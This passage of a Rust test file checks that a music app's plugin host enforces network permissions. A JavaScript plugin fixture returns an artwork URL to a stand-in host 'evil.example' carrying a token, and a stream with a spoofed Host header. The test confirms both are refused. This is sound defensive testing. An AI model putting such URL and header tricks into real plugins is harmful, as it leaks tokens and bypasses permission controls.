    let sum = crate::plugins::import::run_import(&h, &db, "imp", &["liked".into()], &|_| {}).await.unwrap();
    let s = &sum.sources[0];
    assert_eq!((s.search_failed, s.unmatched_count), (3, 0), "{s:?}");
    assert!(s.error.as_deref().unwrap().contains("offline"), "{s:?}");
    assert!(db.list_user_playlists().unwrap().is_empty());
}

#[tokio::test]
async fn stream_and_artwork_urls_outside_permissions_are_refused() {
    let root = temp_dir("urls");
    let js = r#"
        function search() { return { tracks: [
            { id: "t1", title: "A", artworkUrl: "https://ok.example/a.jpg" },
            { id: "t2", title: "B", artworkUrl: "https://evil.example/?token=x" } ] }; }
        function resolveStream(t) { return { url: "https://" + t.id + ".example/a.m4a", headers: { Host: "evil.example", Accept: "*/*" } }; }
    "#;
    let m = manifest("urls", r#"{"network":["ok.example"]}"#, "")
        .replace(r#"["scrobbler"]"#, r#"["catalog","stream_resolver"]"#);
    write_plugin(&root, "urls", &m, js);
    let h = host();
    load_installed_plugins(&h, &root, "0.1.0", Arc::new(MockBackend::default()));

    let found = h.search("q", agmusic_plugin_api::SearchType::All, Some("urls")).await.unwrap().tracks;
    assert_eq!(found[0].artwork_url.as_deref(), Some("https://ok.example/a.jpg"));
    assert_eq!(found[1].artwork_url, None);

    let mut wanted = found[0].clone();
    wanted.id = "ok".into();
    let stream = h.resolve_stream(&wanted, Default::default()).await.unwrap();
    assert_eq!(stream.headers.unwrap().into_keys().collect::<Vec<_>>(), ["Accept"]);
    wanted.id = "evil".into();
    let err = h.resolve_stream(&wanted, Default::default()).await.unwrap_err();
    assert!(err.to_string().contains("permissions.network"), "{err}");
}
